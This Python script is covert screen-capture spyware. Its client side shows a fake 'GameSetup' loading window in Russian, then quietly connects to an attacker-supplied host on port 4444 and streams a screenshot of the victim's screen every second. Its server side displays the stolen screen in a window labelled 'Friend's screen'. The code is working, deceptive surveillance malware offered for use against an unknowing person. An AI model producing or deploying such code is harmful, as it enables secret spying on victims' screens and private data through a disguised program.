import sys, socket, struct, time, io

MODE = sys.argv[1] if len(sys.argv) > 1 else "client"
HOST = "ТВОЙ_IP_ИЛИ_ТУННЕЛЬ"
PORT = 4444

if MODE == "server":
    from PIL import Image, ImageTk
    from io import BytesIO
    import tkinter as tk
    srv = socket.socket(); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", PORT)); srv.listen(1)
    conn, addr = srv.accept()
    root = tk.Tk(); root.title("Экран друга")
    label = tk.Label(root); label.pack()
    def recv_exact(n):
        buf = b""
        while len(buf) < n:
            c = conn.recv(n - len(buf))
            if not c: return None
            buf += c
        return buf
    def update():
        hdr = recv_exact(4)
        if not hdr: root.destroy(); return
        size = struct.unpack("!I", hdr)[0]
        data = recv_exact(size)
        if not data: root.destroy(); return
        photo = ImageTk.PhotoImage(Image.open(BytesIO(data)))
        label.config(image=photo); label.image = photo
        root.after(50, update)
    update(); root.mainloop()
else:
    from PIL import ImageGrab
    import tkinter as tk
    w = tk.Tk(); w.title("GameSetup")
    tk.Label(w, text="Загрузка игры... 0%").pack(padx=40, pady=20)
    w.after(3000, w.destroy); w.mainloop()
    s = socket.socket(); s.connect((HOST, PORT))
    while True:
        buf = io.BytesIO(); ImageGrab.grab().save(buf, "JPEG", quality=60)
        data = buf.getvalue()
        s.sendall(struct.pack("!I", len(data)) + data)
        time.sleep(1)
